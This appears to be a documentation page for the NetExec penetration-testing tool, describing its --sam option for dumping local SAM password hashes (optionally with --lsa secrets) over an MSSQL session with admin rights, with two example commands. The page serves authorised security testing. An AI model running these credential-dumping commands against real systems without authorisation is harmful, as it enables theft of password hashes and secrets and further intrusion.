# Dump SAM

### Dump SAM hashes over MSSQL using methods from secretsdump.py

`--sam` is available on the **MSSQL** protocol (as with SMB/WinRM), so you can extract local SAM hashes when you have admin via SQL without a separate registry hive workflow.

{% hint style="warning" %}
Requires local admin on the host (via the MSSQL session). Not a privilege escalation path by itself.
{% endhint %}

#### Usage

```bash
nxc mssql <ip> -u user -p 'PASSWORD' --sam
```

You can combine this with `--lsa` in a single run:

```bash
nxc mssql <ip> -u user -p 'PASSWORD' --sam --lsa
```

#### References

{% embed url="https://x.com/al3x_n3ff/status/1991904351841919097" %}
